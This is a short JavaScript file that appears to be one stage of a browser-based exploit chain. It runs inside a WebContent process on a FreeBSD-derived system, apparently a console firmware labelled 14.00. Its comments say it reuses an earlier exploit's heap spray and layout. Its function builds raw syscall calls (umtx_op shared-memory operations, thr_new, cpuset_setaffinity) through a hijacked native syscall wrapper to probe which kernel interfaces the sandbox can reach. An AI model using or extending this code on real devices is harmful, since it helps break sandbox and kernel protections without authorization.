// Sandbox attack-surface probe, Batch 5 (minimal plan).
//
// Kept deliberately small so its compilation inside the native stage does not
// push WebContent over its memory limit. The full exploit spray and heap
// layout are the winning 14.00 configuration; only the probe calls differ.
//
// UMTX_OP_SHM=16; flags: CREAT=1, LOOKUP=2, DESTROY=4, ALIVE=8.
// _umtx_op(obj, op, val, uaddr1, uaddr2): the SHM key is uaddr1, flags are val.
// thr_new(0,0) and thr_new(zeroed,0x80) test native-thread reachability.
// cpuset_setaffinity tests both cpuset_t sizes.

globalThis.PROBE_OUTPUTS = [];

function poc_run() {
  const s = (tag, id, args) => ({ rax: id, address: native_context.targets.syscall_wrapper, args: args, tag: tag });
  const key = malloc(8);
  const param = malloc(0x80);
  const mask16 = malloc(16);
  const mask32 = malloc(32);
  write32(mask16, 1);
  write32(mask32, 1);
  return [
    s('umtx_shm_creat', SYSCALL.umtx_op, [0, 16, 1, key, 0]),
    s('umtx_shm_lookup', SYSCALL.umtx_op, [0, 16, 2, key, 0]),
    s('umtx_shm_alive', SYSCALL.umtx_op, [0, 16, 8, key, 0]),
    s('umtx_shm_destroy', SYSCALL.umtx_op, [0, 16, 4, key, 0]),
    s('thr_new_null', SYSCALL.thr_new, [0, 0]),
    s('thr_new_zeroed', SYSCALL.thr_new, [param, 0x80]),
    s('cpuset_setaffinity_16', SYSCALL.cpuset_setaffinity, [3, -1, -1, 16, mask16]),
    s('cpuset_setaffinity_32', SYSCALL.cpuset_setaffinity, [3, -1, -1, 32, mask32]),
    { address: native_context.targets.errno_fn, args: [], tag: 'errno' },
  ];
}
